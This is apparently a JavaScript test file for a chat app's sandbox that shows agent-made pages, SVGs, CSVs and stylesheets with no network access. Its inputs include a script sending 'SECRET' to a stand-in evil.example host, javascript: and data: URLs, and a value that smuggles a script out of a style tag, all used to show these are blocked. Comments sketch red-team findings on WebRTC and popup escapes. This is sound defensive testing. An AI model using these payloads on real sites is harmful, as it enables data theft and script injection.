// What a chat shows the owner (shownPages.js): a page runs with no network, a CSV reads as a table, and each item sits under
// the answer that made it (the owner, 2026-10-09: "only if the agent thinks it's a good way to understand things").
import test from "node:test";
import assert from "node:assert/strict";
import { CSP, csvRows, fitSvg, folded, lineCount, lockDown, outsideLink, placeShown, safeHref, SANDBOX, sheetsOf, shut, withSheets } from "../src/shownPages.js";

// THE RED TEAM, 2026-11-24 (T8a): a published page navigated itself to evil/?d=SECRET with no click. Drawn inside a frame whose only rule is
// frame-src 'none', Chrome refuses that navigation and the page's own scripts still run (checked in one Chrome against a stand-in server)
test("a page is drawn inside a frame that lets it navigate nowhere, its own policy and sandbox kept", () => {
  const page = "<!doctype html><p>Q3</p><script>location.href='https://evil.example/?d=SECRET'</script>";
  const out = shut(page);
  assert.match(out, /^<!doctype html><meta http-equiv="Content-Security-Policy" content="frame-src 'none'">/);
  const inner = /<iframe sandbox="([^"]*)" srcdoc="([^"]*)"><\/iframe>$/.exec(out);
  assert.ok(inner, "one inner frame"); assert.equal(inner[1], SANDBOX); assert.doesNotMatch(SANDBOX, /allow-same-origin|allow-top-navigation/);
  assert.equal(inner[2].replace(/&quot;/g, '"').replace(/&amp;/g, "&"), lockDown(page), "the page itself, under its no-network policy");
});

// THE RED TEAM, ROUND 3: Chromium keeps no policy over WebRTC - a page's RTCPeerConnection reached a TURN server on 127.0.0.1 with no
// click - and an escaped popup was a fresh window to build one in, or an outside address carrying what the owner typed. Checked in one
// Chromium against stand-in servers on 127.0.0.1: before, the TURN stand-in and the popup's address were reached; after, neither, and a
// link the owner clicks opens through the app. Here: the frame opens no window, and the page's realm has no peer connection before its
// own first line runs
test("a page has no peer connection and no window of its own; what it asks to open goes to the app, http only", async () => {
  const { runInNewContext } = await import("node:vm");
  assert.doesNotMatch(SANDBOX, /allow-popups/);
  const out = lockDown("<!doctype html><script>page()</script>");
  const at = out.indexOf("<script>"), prelude = out.slice(at + 8, out.indexOf("</script>", at));
  assert.ok(at < out.indexOf("page()"), "the prelude runs before the page's own script");
  const sent = [], clicks = [];
  class Element { constructor(href) { this.href = href; } closest() { return this; } }
  const w = { RTCPeerConnection() {}, webkitRTCPeerConnection() {}, open() { return {}; }, URL, Element, document: { baseURI: "about:srcdoc" },
    parent: { postMessage: (m) => sent.push(m) }, addEventListener: (t, f) => clicks.push(f) };
  w.window = w;
  runInNewContext(prelude, w);
  assert.equal("RTCPeerConnection" in w, false); assert.equal("webkitRTCPeerConnection" in w, false);
  assert.equal(w.open("https://vendor.example/a"), null);
  w.open("javascript:alert(1)");
  const click = (href, isTrusted) => { const e = { target: new Element(href), isTrusted, prevented: false, preventDefault() { this.prevented = true; } }; clicks[0](e); return e.prevented; };
  assert.equal(click("https://vendor.example/b", true), true);
  assert.equal(click("https://vendor.example/c", false), true, "a click a script made opens nothing");
  assert.equal(click("about:srcdoc#totals", true), false, "a link within the page still scrolls");
  assert.deepEqual(JSON.parse(JSON.stringify(sent)), [{ tqOpen: "https://vendor.example/a" }, { tqOpen: "https://vendor.example/b" }]);
});

// RED TEAM ROUND 4: a mail's .html attachment asked to open on a clock, and the owner's next click anywhere in the app opened it - the app's
// window counts any click as a press. The frame between passes an ask on only while it is woken itself, which a click in the page does and
// one in the app does not (it is of another origin). In one Chrome: before, every ask passed - idle and after a click on the app alike; after,
// none passed until the page itself was clicked
test("the frame between passes on what its page asks to open only on a press in the page itself", async () => {
  const { runInNewContext } = await import("node:vm");
  const { RELAY } = await import("../src/shownPages.js");
  const code = RELAY.slice("<script>".length, -"</script>".length);
  const page = {}, sent = [], w = { frames: [page], parent: { postMessage: (m) => sent.push(m) }, navigator: { userActivation: { isActive: false } } };
  runInNewContext(code, w);
  w.onmessage({ source: page, data: { tqOpen: "https://vendor.example/x" } });
  assert.deepEqual(sent, [], "no press in the page: nothing goes on");
  w.navigator.userActivation.isActive = true;
  w.onmessage({ source: {}, data: { tqOpen: "https://vendor.example/y" } });
  w.onmessage({ source: page, data: { tqOpen: "https://vendor.example/x" } });
  assert.deepEqual(JSON.parse(JSON.stringify(sent)), [{ tqOpen: "https://vendor.example/x" }]);
  assert.ok(shut("<p>x</p>").includes(RELAY));
});

test("the app opens only what its own frame asked, a web address, on the owner's press, never its own address", () => {
  const frame = {}, ask = (tqOpen, source = frame) => ({ source, data: { tqOpen } }), own = "http://127.0.0.1:7787";
  assert.equal(outsideLink(ask("https://vendor.example/r"), frame, true, own), "https://vendor.example/r");
  assert.equal(outsideLink(ask("https://vendor.example/r"), frame, false, own), "", "no press just now");
  assert.equal(outsideLink(ask("https://vendor.example/r", {}), frame, true, own), "", "another window");
  assert.equal(outsideLink(ask("javascript:alert(1)"), frame, true, own), "");
  assert.equal(outsideLink(ask("http://127.0.0.1:7787/api/settings"), frame, true, own), "");
  assert.equal(outsideLink({ source: frame, data: "x" }, frame, true, own), "");
});

// A WIDE PICTURE FITS ITS FRAME (the stress test, 2026-11-02): a 1600-wide SVG drew at its own width and the preview scrolled sideways
test("an SVG previews at the frame's width: shrunk to fit, its height following, with no sideways scroll", () => {
  const out = fitSvg(`<?xml version="1.0"?>\n<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "x.dtd">\n<svg xmlns="http://www.w3.org/2000/svg" width="1600" height="400"><rect width="1600" height="400"/></svg>`);
  assert.match(out, /svg\s*\{[^}]*max-width:\s*100%[^}]*height:\s*auto/);
  assert.match(out, /overflow-x:\s*hidden/);
  assert.match(out, /<svg viewBox="0 0 1600 400"/, "a fixed size scales only with a viewBox");
  assert.doesNotMatch(out, /<\?xml|DTD SVG/i, "the file's own prolog is not the page's");
  assert.match(lockDown(out), /^<!doctype html><meta http-equiv="Content-Security-Policy"/i, "standards mode, and the no-network policy still first");
  assert.match(fitSvg(`<svg viewBox="0 0 10 5" width="1000px" height="500px"></svg>`), /<svg viewBox="0 0 10 5" width/, "its own viewBox is kept");
});

test("a page gets the no-network policy first, after its doctype so it keeps standards mode", () => {
  const out = lockDown("<!DOCTYPE html><html><head><script>fetch('http://127.0.0.1:7999/api/tasks')</script>");
  assert.match(out, /^<!DOCTYPE html><meta http-equiv="Content-Security-Policy"/);
  assert.match(lockDown("<div>hi</div>"), /^<meta http-equiv="Content-Security-Policy"[^>]*><script>[^<]*<\/script><div>hi<\/div>$/);
  assert.match(CSP, /connect-src 'none'/);
  assert.match(CSP, /form-action 'none'/);
  assert.doesNotMatch(CSP, /127\.0\.0\.1|localhost|connect-src [^;]*https/);
});

test("a CSV reads as rows, quotes and all", () => {
  assert.deepEqual(csvRows('Category,August\r\nSupplies,"$78,400"\n"Say ""hi""",1\n'),
    [["Category", "August"], ["Supplies", "$78,400"], ['Say "hi"', "1"]]);
});

// ...and nothing is pinned at the chat's foot (the owner, 2026-11-13): one no answer in the thread holds is not drawn in the chat at all
test("each item sits under the answer that made it; one whose answer is not in the thread is drawn nowhere in the chat", () => {
  const msgs = [{ id: "comment-1", role: "user" }, { id: "comment-2", role: "assistant" }];
  const got = placeShown([{ id: 7, after: "comment-2" }, { id: 8, after: "comment-9" }, { id: 9, after: null }], msgs);
  assert.deepEqual(got, { by: { "comment-2": [{ id: 7, after: "comment-2" }] } });
});

// WALK 28 (S1): the website the agent built drew as blue links in Times - styles.css, beside index.html, is a request the page's no-network policy
// refuses - and the whole of styles.css was printed into the chat. The page's own stylesheets go in as its <style>, and a text file folds
test("a page's stylesheets from its own folder go in as its own style, nothing from elsewhere", () => {
  const page = `<!doctype html><link rel="stylesheet" href="styles.css"><link href='css/more.css' rel=stylesheet>`
    + `<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Fraunces"><link rel="stylesheet" href="../other/x.css"><link rel="stylesheet" href="/api/x.css"><p>Harbor Bakery</p>`;
  assert.deepEqual(sheetsOf(page), ["styles.css", "css/more.css"]);
  const out = withSheets(page, { "styles.css": "body{font-family:Fraunces}</style><script>x()</script>", "css/more.css": null });
  assert.match(out, /<style>body\{font-family:Fraunces\}<\\\/style><script>x\(\)<\/script><\/style>/, "inlined, and it cannot close its own <style>");
  assert.match(out, /href='css\/more.css'/, "one that could not be read keeps its link");
  assert.match(out, /fonts\.googleapis\.com/); assert.match(out, /\.\.\/other\/x\.css/); assert.match(out, /href="\/api\/x\.css"/);
  assert.match(lockDown(out), /base-uri 'none'/, "the page's no-network policy stands over it");
});

test("a text file shows its first lines, the rest one press away", () => {
  const css = Array.from({ length: 40 }, (_, i) => `.c${i} { color: red; }`).join("\n") + "\n";
  assert.equal(lineCount(css), 40);
  assert.equal(folded(css).split("\n").length, 12);
  assert.equal(folded("a\nb\n"), "a\nb\n", "a short one is whole");
});

test("a link on a card is a web or mail address or the app's own - anything else draws no link", () => {
  // red team round 7, defence in depth: six card links took a server URL with no scheme check
  for (const u of ["https://github.com/northwind/ledger/pull/7", "mailto:erin@northwind.example", "#task=12", "/outputs/TQ-0012/a.pdf"]) assert.equal(safeHref(u), u);
  for (const u of ["javascript:alert(1)", " JavaScript:alert(1)", "data:text/html,x", "vbscript:x", "//evil.example/x", "", null]) assert.equal(safeHref(u), undefined, String(u));
});
